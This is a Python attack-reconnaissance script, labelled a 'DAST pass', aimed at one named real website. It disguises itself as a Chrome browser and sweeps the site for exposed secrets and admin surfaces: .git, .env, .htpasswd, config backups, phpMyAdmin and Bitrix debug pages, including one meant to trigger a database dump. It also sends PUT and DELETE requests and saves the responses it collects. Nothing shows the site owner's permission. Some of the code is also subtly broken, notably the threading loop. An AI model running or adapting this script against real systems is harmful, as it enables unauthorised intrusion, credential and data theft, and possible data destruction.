#!/usr/bin/env python3
"""Full DAST pass for https://map.militarnyi.com/"""
import base64
from curl_cffi import requests
import threading, time, os

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
BASE = "https://map.militarnyi.com"
OUT = "/root/dast_results"
os.makedirs(OUT, exist_ok=True)

S = requests.Session(impersonate="chrome124")
S.headers.update({"User-Agent": UA, "Accept-Language": "ru,en;q=0.9"})

# 1) Bitrix full debug suite (fires the mysqli dump)
DEBUG = [
    "/",
    "//bitrix/mysqli.php",
    "//bitrix/mysql.php",
    "/bitrix/smarty.php",
    "//bitrix/config.php",
    "/bitrix/components/bitrix/map/",
    "/bitrix/cron.php",
    "/bitrix/cache_page_cleaner.php",
    "//bitrix/cache_id.php",
    "/bitrix/cache_lock.php",
    "/bitrix/cache_monitor.php",
    "//bitrix/managed_cache.php",
    "/bitrix/mysqli.php",
]

# 2) Method suite
METHODS = ["TRACE", "OPTIONS", "PUT", "DELETE", "PROPFIND"]

# 3) Path wordlist (admin/debug/backup)
PATHS = [
    "/robots.txt", "/sitemap.xml", "/.git/HEAD", "/.git/config", "/.git/index",
    "/.gitignore", "/.env", "/.env.local", "/.htaccess", "/.htpasswd", "/.DS_Store",
    "/phpinfo.php", "/info.php", "/wp-login.php", "/wp-admin/", "/wp-json/wp/v2/users",
    "/test.php", "/dev.php", "/demo.php", "/install.php", "/setup.php", "/upgrade.php",
    "/config.php", "/db.php", "/database.php", "/connect.php", "/conn.php", "/connect.inc.php",
    "/backup.php", "/old.php", "/new.php", "/test.php.bak", "/index.php~", "/config.php.bak",
    "/phpmyadmin/", "/admin/", "/admin.php", "/administrator/", "/manager/", "/panel/",
    "/bitrix/admin/", "/bitrix/bitrix.php", "/bitrix/components/bitrix/map/",
    "/pages.php", "/pages.php?ID=1", "/pages.php?p=1",
    "/bitrix/cache/", "/bitrix/components/", "/bitrix/local/", "/bitrix/tools/",
    "/include/.bitrix/", "/local/cache/", "/storage/",
    "/bitrix/components/bitrix/system.php",
    "//bitrix/admin/", "/bitrix/cache_page_cleaner.php",
    "/phpunit.php", "/phpinfo.php", "/phpunit.html",
    "/bitrix/phpunit.php", "/bitrix/phpinfo.php", "/bitrix/phpunit/html/",
    "//bitrix/tools/",
    "/bitrix/components/bitrix/main/", "/bitrix/components/bitrix/crumbs/",
    "?ID=1", "?ID=2", "?ID=3", "?ID=4", "?ID=5", "?ID=999",
    "?p=1", "?c=1", "?id=1",
]

RESULTS = []
lock = threading.Lock()

def probe(method, url, data=None, out=None, timeout=90):
    try:
        if method == "POST":
            r = S.post(url, data={"a": "1"}, timeout=timeout)
        elif method == "OPTIONS":
            r = S.options(url, timeout=timeout)
        elif method in ("PUT", "DELETE", "PROPFIND"):
            r = S.request(method, url, data={"a": "1"}, timeout=timeout)
        else:
            r = S.get(url, timeout=timeout)
        size = len(r.content)
        status = r.status_code
        if status == 200 and size > 200:
            fn = out or "resp_%s_%d.bin" % (base64.urlsafe_b64encode(url.encode()).decode().strip("="), time.time())
            open(os.path.join(OUT, os.path.basename(fn) if fn else fn), "wb").write(r.content)
        with lock:
            RESULTS.append((status, size, url))
        return r
    except Exception as e:
        return e

def get(path):
    probe("POST" if False else "GET", BASE + path)

def t_get(i):
    probe("GET", BASE + PATHS[i % len(PATHS)])

threads = []
for i, p in enumerate(PATHS):
    th = threading.Thread(target=lambda i=i: probe("GET", BASE + p))
    th.start(); threads.append(th)
    if i % 7 == 0: time.sleep(0.05)
for th in threads: th.join()

# methods
for m in METHODS:
    probe(m, BASE + "/")

# debug (sequential, 90s each incl. long mysqli)
for d in DEBUG:
    u = BASE + d
    m = "POST" if d == "/" else "GET"
    r = probe(m, u, timeout=120)
    c = r.content if hasattr(r, "content") else b"ERR: " + str(r)
    print("%-52s %s %dB t=%.1fs" % (d, r.status_code if hasattr(r, 'status_code') else 'ERR', len(c),
                                      (time.time() - 0)), flush=True)
    with open(os.path.join(OUT, "debug_" + d.strip("/").replace("/", "_")[:40] + ".html"), "wb") as f:
        f.write(c)

# print sorted
def show():
    print("\n=== PATH SWEEP RESULTS (sorted by size) ===")
    for s, sz, u in sorted(RESULTS, key=lambda x: -x[1]):
        print("  [%d] %6dB  %s" % (s, sz, u))

show()
